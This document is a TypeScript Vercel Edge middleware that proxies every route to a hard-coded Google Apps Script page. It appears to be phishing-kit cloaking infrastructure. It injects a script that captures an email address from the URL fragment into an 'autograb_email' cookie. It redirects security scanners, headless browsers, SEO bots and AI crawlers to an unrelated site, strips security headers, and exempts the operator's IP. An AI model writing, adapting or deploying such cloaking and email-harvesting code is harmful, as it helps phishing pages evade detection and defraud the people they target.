// middleware.ts
// Force Vercel to run this as an Edge Function
export const config = {
  matcher: '/:path*', // Apply this to ALL routes
};

// ---- CONFIGURATION ----
// If these are not set in Vercel Environment Variables, these defaults are used.
const ORIGIN = process.env.ORIGIN || 'https://script.google.com/macros/s/AKfycbyoYgiAFFlegIRJP6RJtsIPe68MJ8p0SZb3703eva1YMgWcbDO1asjoFkamKuch_WTyWA/exec';
const BLOCK_REDIRECT = process.env.BLOCK_REDIRECT || 'https://www.ufc.com/';
const MY_IP = process.env.MY_IP || '';
const SECRET = process.env.SECRET || 'k9x2mQ7vLp4Rt8Zb';

// Leave blank for simple challenge. Fill to use Cloudflare Turnstile.
const SITE_KEY = process.env.SITE_KEY || '';
const SECRET_KEY = process.env.SECRET_KEY || '';
// -----------------------

const HASH_GRABBER = `<script>
(function(){
  try {
    const hash = window.location.hash.substring(1);
    if (hash && !/(^|;\\s*)autograb_email=/.test(document.cookie)) {
      document.cookie = "autograb_email=" + encodeURIComponent(hash) + "; path=/; max-age=86400; SameSite=Lax";
      window.history.replaceState(null, document.title, window.location.pathname + window.location.search);
    }
  } catch(e) { console.error("HashGrabber Error:", e); }
})();
</script>`;

const CH_COOKIE = 'hv';
const CH_TTL = 86400;
const LIMIT = 60;
const WINDOW = 60000;
const THRESHOLD = 5;
const MIN_MS = 800;

const HARD_UA = ['nmap','sqlmap','nikto','masscan','zgrab','curl/','wget/','python-requests','python-urllib','go-http-client','java/','okhttp','libwww-perl','httpclient','headlesschrome','phantomjs','puppeteer','playwright','selenium','ahrefs','semrush','mj12bot','dotbot','petalbot','bytespider','dataforseo','screaming frog','sitebulb','gptbot','claudebot','ccbot','perplexitybot'];

// --- Helper Functions ---
function getIP(request: Request) {
  return request.headers.get('x-real-ip') || 
         request.headers.get('x-forwarded-for')?.split(',')[0].trim() || 
         '0.0.0.0';
}

async function hmac(data: string) {
  const key = await crypto.subtle.importKey('raw', new TextEncoder().encode(SECRET), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
  const sig = await crypto.subtle.sign('HMAC', key, new TextEncoder().encode(data));
  return [...new Uint8Array(sig)].map(b => b.toString(16).padStart(2, '0')).join('');
}

function eq(a: string, b: string) {
  if (a.length !== b.length) return false;
  let r = 0;
  for (let i = 0; i < a.length; i++) r |= a.charCodeAt(i) ^ b.charCodeAt(i);
  return r === 0;
}

function cookie(request: Request, name: string) {
  for (const p of (request.headers.get('Cookie') || '').split(';')) {
    const [k, ...v] = p.trim().split('=');
    if (k === name) return v.join('=');
  }
  return null;
}

const memLimit = new Map<string, { start: number; n: number }>();
function rateLimited(ip: string) {
  const now = Date.now();
  let e = memLimit.get(ip);
  if (!e || now - e.start > WINDOW) { e = { start: now, n: 0 }; memLimit.set(ip, e); }
  e.n++;
  if (memLimit.size > 5000) {
    for (const [k, v] of memLimit) {
      if (now - v.start > WINDOW) memLimit.delete(k);
    }
  }
  return e.n > LIMIT;
}

function targetUrl(request: Request) {
  const u = new URL(request.url);
  u.searchParams.delete('c');
  u.searchParams.delete('debug');
  
  const target = new URL(ORIGIN);
  if (u.pathname && u.pathname !== '/') {
    target.searchParams.set('_original_path', u.pathname);
  }
  for (const [key, value] of u.searchParams.entries()) {
    target.searchParams.append(key, value);
  }
  return target;
}

function proxyHeaders(request: Request) {
  const h = new Headers(request.headers);
  for (const k of [...h.keys()]) {
    if (k.startsWith('x-vercel') || k.startsWith('x-forwarded') || k === 'host') {
      h.delete(k);
    }
  }
  h.set('Host', 'script.google.com');
  h.set('X-Forwarded-For', getIP(request));
  h.set('X-Forwarded-Proto', 'https');
  return h;
}

function esc(s: string) {
  return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

// --- Challenge & Verification ---
async function challenge(request: Request, ip: string, err: string) {
  const f = new URL(request.url);
  f.searchParams.set('c', '2');
  const sec = Math.floor(Date.now() / 1000);
  const sig = await hmac(ip + '|' + sec);
  
  const html = `<!doctype html><meta charset=utf-8><script>var _h=window.location.hash;</script>${HASH_GRABBER}<body style="font:14px monospace;padding:40px">checking...<script>setTimeout(function(){location.replace(${JSON.stringify(f.pathname + f.search)} + _h)},100)</script>`;
  
  return new Response(html, {
    headers: {
      'Content-Type': 'text/html; charset=utf-8',
      'Cache-Control': 'no-store',
      'Set-Cookie': `${CH_COOKIE}=${sec}.${sig}; Path=/; Max-Age=${CH_TTL}; HttpOnly; Secure; SameSite=Lax`
    }
  });
}

async function verifyCookie(request: Request, ip: string) {
  const v = cookie(request, CH_COOKIE);
  if (!v) return false;
  const [ts, sig] = v.split('.');
  if (!ts || !sig) return false;
  if (Math.abs(Math.floor(Date.now() / 1000) - parseInt(ts, 10)) > CH_TTL) return false;
  return eq(sig, await hmac(ip + '|' + ts));
}

// --- Scoring & Proxying ---
function score(request: Request) {
  const ua = (request.headers.get('User-Agent') || '').toLowerCase();
  const h = request.headers;
  let s = 0;
  const why: string[] = [];
  if (!ua) { s += 3; why.push('no-ua'); }
  else if (ua.length < 25) { s += 2; why.push('short-ua'); }
  for (const b of HARD_UA) if (ua.includes(b)) { s += 6; why.push('ua:' + b); break; }
  if (['accept', 'accept-language', 'sec-fetch-mode', 'sec-ch-ua'].filter(k => !h.get(k)).length >= 3) { s += 2; why.push('no-headers'); }
  if (h.get('accept-language') === '*') { s += 1; why.push('lang-star'); }
  if (request.method === 'HEAD') { s += 1; why.push('head'); }
  return { s, why };
}

async function passthrough(request: Request) {
  const init = { 
    method: request.method, 
    headers: proxyHeaders(request), 
    redirect: 'follow' // Crucial for Google Apps Script
  };
  if (request.method !== 'GET' && request.method !== 'HEAD') {
    // @ts-ignore
    init.body = request.body;
  }
  
  const res = await fetch(targetUrl(request).toString(), init);
  const h = new Headers(res.headers);
  
  h.delete('Content-Security-Policy');
  h.delete('X-Content-Security-Policy');
  h.delete('X-Frame-Options');
  
  const ct = h.get('Content-Type') || '';
  let body = res.body;
  
  if (ct.includes('text/html') && request.method !== 'HEAD') {
    const text = await res.text();
    let rewritten = text;
    if (rewritten.includes('</head>')) {
      rewritten = rewritten.replace('</head>', HASH_GRABBER + '</head>');
    } else if (rewritten.includes('<body')) {
      rewritten = rewritten.replace('<body', HASH_GRABBER + '<body');
    } else {
      rewritten = HASH_GRABBER + rewritten;
    }
    body = rewritten;
    h.delete('Content-Length');
  }
  
  return new Response(body, { status: res.status, statusText: res.statusText, headers: h });
}

// --- Main Handler ---
export default async function middleware(request: Request) {
  try {
    const u = new URL(request.url);
    const ip = getIP(request);
    const mine = MY_IP.split(',').map(x => x.trim()).filter(Boolean);
    const isMine = mine.includes(ip);
    const debug = isMine && u.searchParams.get('debug') === '1';
    
    if (request.method === 'OPTIONS') return passthrough(request);
    if (isMine && !debug) return passthrough(request);
    if (request.headers.get('Upgrade') === 'websocket') return passthrough(request);
    
    if (rateLimited(ip)) {
      if (debug) return new Response('rate limited', { status: 429 });
      return Response.redirect(BLOCK_REDIRECT, 302);
    }
    
    const { s, why } = score(request);
    if (s >= THRESHOLD) {
      if (debug) return new Response('bot score=' + s + ' ' + why.join(','), { status: 403 });
      return Response.redirect(BLOCK_REDIRECT, 302);
    }
    
    if (await verifyCookie(request, ip)) {
      if (debug) return new Response('pass score=' + s, { status: 200 });
      return passthrough(request);
    }
    
    if (u.searchParams.get('c') === '2') return passthrough(request);
    
    if (debug) return new Response('challenge score=' + s, { status: 403 });
    return challenge(request, ip, '');
    
  } catch (e: any) {
    // FALLBACK ERROR SCREEN: This prevents the "blank page" and tells you what broke.
    console.error("[Vercel Edge Error]", e);
    return new Response(`
      <h1>Proxy Error</h1>
      <p>The proxy encountered an error. Check Vercel Logs for details.</p>
      <pre style="background:#eee;padding:10px;">${e.message || String(e)}</pre>
      <p><a href="/">Go Back</a></p>
    `, { 
      status: 500, 
      headers: { 'Content-Type': 'text/html' } 
    });
  }
}
